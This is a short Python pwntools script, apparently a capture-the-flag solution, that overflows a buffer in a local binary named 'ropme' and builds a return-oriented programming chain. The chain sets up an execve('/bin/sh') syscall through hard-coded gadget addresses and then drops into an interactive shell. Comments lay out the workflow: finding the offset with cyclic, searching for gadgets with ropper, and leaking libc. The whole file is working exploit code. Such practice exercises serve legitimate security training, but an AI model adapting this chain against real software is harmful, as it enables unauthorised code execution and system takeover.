from pwn import *

# use search '/bin/sh' in gdb
# use cyclic to find the size of the buffer
# use cyclic -l 'some_addr' e.g cylic -l eaaa

# download ropper
# ropper -f ropme --search "xor rdx"
# use libc.rip

p = process("./ropme")

# libc = ELF("Lib_wtv.so")
# libc.address = printf_leak - libc.symbols['printf']

# Thinking process
"""
padding
pop rdi
binsh addr
"""

# libc.symbols['printf']

# p.elf.symbols['main']

binsh = 0x404028
pop_rdi_rsi = 0x40118e
xor_rdx = 0x401191
syscall = 0x401197
pop_rax = 0x401195

exploit = b'A' * 16
exploit += p64(pop_rdi_rsi)
exploit += p64(binsh)
exploit += p64(0)
exploit += p64(xor_rdx)
exploit += p64(pop_rax)
exploit += p64(0x3B)
exploit += p64(syscall)

p.sendlineafter(b"It's time to ROP!\n", exploit)
p.interactive()